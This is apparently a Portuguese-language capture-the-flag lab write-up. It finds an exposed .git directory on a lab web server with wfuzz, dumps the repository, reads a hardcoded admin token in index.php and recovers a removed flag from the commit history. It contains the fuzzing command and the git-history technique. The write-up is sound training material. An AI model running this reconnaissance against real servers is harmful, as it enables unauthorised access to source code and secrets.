# Relatório de Exploração da Aplicação Web - 10.10.0.5

## Objetivo

O objetivo principal deste exercício foi identificar e recuperar a **flag de acesso** da aplicação web em `10.10.0.5`, demonstrando uma exploração bem-sucedida de vulnerabilidade presente no servidor.

---

## 1. Descoberta de Diretórios e Arquivos Ocultos (Fuzzing)

**Ferramenta Utilizada:** `wfuzz`  

**Comando Executado:**
```bash
wfuzz -c -z file,/usr/share/wordlists/dirb/common.txt --hh 258 http://10.10.0.5/FUZZ
```
**Análise:**

Foi realizado fuzzing de diretórios e arquivos na porta 80 do alvo (`http://10.10.0.5`).  

O filtro `--hh 258` foi utilizado para ocultar respostas com tamanho específico, permitindo focar em resultados incomuns.

**Resultado relevante:**  
Resposta `200 OK` para `.git/HEAD` (Payload 000000009).

**Conclusão:**  
A presença do diretório `.git` indica que o código-fonte da aplicação está exposto, permitindo potencialmente recuperar commits antigos e arquivos removidos.

---

## Recuperação do Repositório Git

**Ação:**  
Foi realizado download do repositório Git exposto em `http://10.10.0.5/.git/HEAD`.  

O fetch dos objetos do Git confirmou a recuperação do código-fonte.

**Localização do Código Recuperado:**  
```bash
./aula-gitdumper
```

**Arquivo de interesse encontrado:**  
```bash
index.php
```


---

## Análise do Código-Fonte (`index.php`)

**Trecho relevante do código:**
```php
<?php
if(isset($_GET['token']) and !empty($_GET['token'])){
    if($_GET['token'] == "Sup3rAdm1nTOk3n"){
        echo "Get the flag: [REDACTED]";
    }else{
        echo "Token errado :p";
    }
}
?>
```

## Conclusão:
Para obter a flag, o parâmetro token precisa ser passado via URL com o valor Sup3rAdm1nTOk3n. No entanto, o valor real da flag não está presente no código ativo, mas apenas no histórico do repositório.

# Análise do Histórico do Repositório

**Commits Relevantes:** 

**Primeiro commit:** `0336eb92ad29707c3303867128be6284a62bd0f`
Mensagem: First commit

Commit mais recente: `7eb5ab9d06eaea0e1f2c800e03220286374337`
Mensagem: Removendo flag

Diferença entre commits (git show):
```diff
- echo "Get the flag: CS{G1t_3Xp0s3d_4tt4ck}";
+ echo "Get the flag: [REDACTED]";
```

## Conclusão:
A flag real foi removida do código ativo, mas ainda está presente no histórico do repositório. Ao inspecionar o commit anterior, foi possível capturá-la.

# Recuperação da Flag

**Comando utilizado para visualizar a flag antiga:**
```bash
git show 7eb5ab9d06eaea0e1f2c800e03220286374337
```

**Flag recuperada:**
```bash
CS{G1t_3Xp0s3d_4tt4ck}
```

**Conclusão Final:**
A exploração foi bem-sucedida. A flag foi recuperada ao identificar o repositório Git exposto, analisar o histórico de commits e extrair a informação sensível removida do código ativo.

# Prints

Veja os registros capturados durante a operação. [Clique aqui para ser redirecionado para a pasta](./fotos)
